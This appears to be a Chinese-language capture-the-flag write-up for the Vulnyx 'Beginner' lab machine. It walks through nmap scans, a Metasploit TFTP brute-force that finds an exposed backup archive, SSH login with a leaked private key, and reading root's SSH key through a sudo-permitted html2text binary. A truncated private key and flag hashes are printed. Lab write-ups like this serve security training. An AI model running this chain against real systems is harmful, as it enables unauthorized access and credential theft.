---
date: 2024-12-08T20:34:14+08:00
title : 'Vulnyx-Beginner'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sVC -O -p 22,80 192.168.31.97 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp open  http    Apache httpd 2.4.56 ((Debian))
|_http-server-header: Apache/2.4.56 (Debian)
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:E3:02:12 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl http://192.168.31.97
<pre>
<b>Hello worker!
It has sensitive exposed files, fix it as soon as possible.
IT Department</b>
</pre>
```

告诉我们有敏感文件，应当及时删除

我们使用gobuster进行扫描，但是并没有收获

```text
$ nmap -sU --top-ports 25 192.168.31.97 -sV -o nmapscan/nmap_udp
PORT      STATE         SERVICE      VERSION
53/udp    closed        domain
67/udp    closed        dhcps
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
111/udp   open|filtered rpcbind
123/udp   open|filtered ntp
135/udp   closed        msrpc
137/udp   open|filtered netbios-ns
138/udp   closed        netbios-dgm
139/udp   open|filtered netbios-ssn
161/udp   open|filtered snmp
162/udp   open|filtered snmptrap
445/udp   open|filtered microsoft-ds
500/udp   closed        isakmp
514/udp   closed        syslog
520/udp   closed        route
631/udp   closed        ipp
998/udp   closed        puparp
1434/udp  closed        ms-sql-m
1701/udp  open|filtered L2TP
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
5353/udp  open|filtered zeroconf
49152/udp open|filtered unknown
49154/udp closed        unknown
MAC Address: 08:00:27:E3:02:12 (Oracle VirtualBox virtual NIC)
```

可以看到 69 tftp 开启了

```text
$ msfconsole
msf6 > use auxiliary/scanner/tftp/tftpbrute
msf6 auxiliary(scanner/tftp/tftpbrute) > set rhosts 192.168.31.97
msf6 auxiliary(scanner/tftp/tftpbrute) > run
[+] Found backup-config on 192.168.31.97
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

$ tftp 192.168.31.97 69
tftp> get backup-config
tftp> quit
$ ls
backup-config  ip.note  nmapscan

$ ./backup-config
Picked up _JAVA_OPTIONS: -Dawt.useSystemAAFontSettings=on -Dswing.aatext=true
invalid file (bad magic number): Exec format error
```

我们看到提示文件类型并不是一个可执行文件

```text
$ strings backup-config
backup/UT
backup/id_rsaUT
zxMN'
-*_2
G'h,R
;tA t
a&al'g0
l"?E_
dslb
,d73
>)JX
|r(~
UdmF
tBLP
!r&_S
aUt3
9[y#Z
5{7$
backup/sshd_configUT
>(r|
xE.H
33?Y
&%UA
V"Hi
Rbv*
lb7p
\'&3
b^4v8o
fE,<
YFX:
azr@
zZ J
ce}Lq{9
D<ug
CMY4?V
33m;
Qyq1{Z5
backup/UT
backup/id_rsaUT
backup/sshd_configUT
```

我们看到里面有文件内容

```text
$ file backup-config
backup-config: Zip archive data, at least v1.0 to extract, compression method=store

$ unzip backup-config
Archive:  backup-config
   creating: backup/
  inflating: backup/id_rsai
  inflating: backup/sshd_config
$ cd backup
$ ls
id_rsa  sshd_config

$ cat sshd_config
Match User boris
    PasswordAuthentication no

$ chmod 600 id_rsa
$ ssh -i id_rsa boris@192.168.31.97
boris@MiWiFi-RD04-srv:~$ id
uid=1000(boris) gid=1000(boris) grupos=1000(boris)

boris@MiWiFi-RD04-srv:~$ cat user.txt
1c539f920aa59947f4ffa073cffdc370

boris@MiWiFi-RD04-srv:~$ sudo /usr/bin/html2text /root/root.txt
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Cannot open input file "/root/root.txt".

boris@MiWiFi-RD04-srv:~$ sudo /usr/bin/html2text /root/.ssh/id_rsa
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
-----BEGIN RSA PRIVATE KEY----- MIIEogIBAAKCAQEAhNACeq9+AH6O1/b3OaUEEIa8/
EmrcLunt8ZJeMKV4fr6bzde
...
AgMuIviN7GZ1VDlPDbaYw1+8keJq4eeYRkjLpxcMDBJJwNQ8h6c= -----END RSA PRIVATE KEY--
---
```

稍微整理一下，让他变得格式化

```text
$ ssh -i id_rsa root@192.168.31.97
root@MiWiFi-RD04-srv:~# id
uid=0(root) gid=0(root) grupos=0(root)

root@MiWiFi-RD04-srv:~# ls
r000000000000000000000000000000t.txt
root@MiWiFi-RD04-srv:~# cat r000000000000000000000000000000t.txt
16bd055a9f14c19d865ebfdcaa22298b
```
